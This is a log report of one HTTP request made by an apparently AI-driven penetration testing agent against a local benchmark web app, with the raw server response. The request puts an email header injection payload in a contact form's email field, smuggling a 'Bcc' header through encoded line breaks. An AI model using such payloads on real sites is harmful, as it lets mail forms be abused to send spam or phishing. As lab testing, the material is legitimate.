# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: tool-call-6a087751cf4dae22a0abbf28
- **Identifier**: contact_email_inject

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 2000
max-requests: 100
method: GET
packet: "POST /contact.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 94\r\nConnection: close\r\n\r\nname=t&email=a@b.com%0aBcc%3A%20x%40y.com&message=hi%0a%0a--%0ahello"
query: {}
redirect-times: 0
runtime_id: 600acb6a-587c-4b21-8447-1e65c1c23c08
timeout: 10
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 782,
  "duration_ms": 16,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: POST http://127.0.0.1:33085/contact.php
[info] request packet (209 bytes):
POST /contact.php HTTP/1.1
Host: 127.0.0.1:33085
Content-Type: application/x-www-form-urlencoded
Content-Length: 94
Connection: close

name=t&email=a@b.com%0aBcc%3A%20x%40y.com&message=hi%0a%0a--%0ahello
[info] response: HTTP/1.1 200 OK (body size: 782)
[info] response packet (954 bytes):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Sun, 06 Dec 2026 08:31:52 GMT
Content-Type: text/html; charset=UTF-8
Connection: close
X-Powered-By: PHP/7.4.33
Content-Length: 770

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contact</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Contact Us</h1>
        <p>Thanks for contacting us, we will be in touch with you shortly.</p>    </div>
</body>
</html>




ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/8_do_http_request_contact_email_inject/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/8_do_http_request_contact_email_inject/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/8_do_http_request_contact_email_inject/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/8_do_http_request_contact_email_inject/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/8_do_http_request_contact_email_inject/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/8_do_http_request_contact_email_inject/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/8_do_http_request_contact_email_inject/manifest.json)
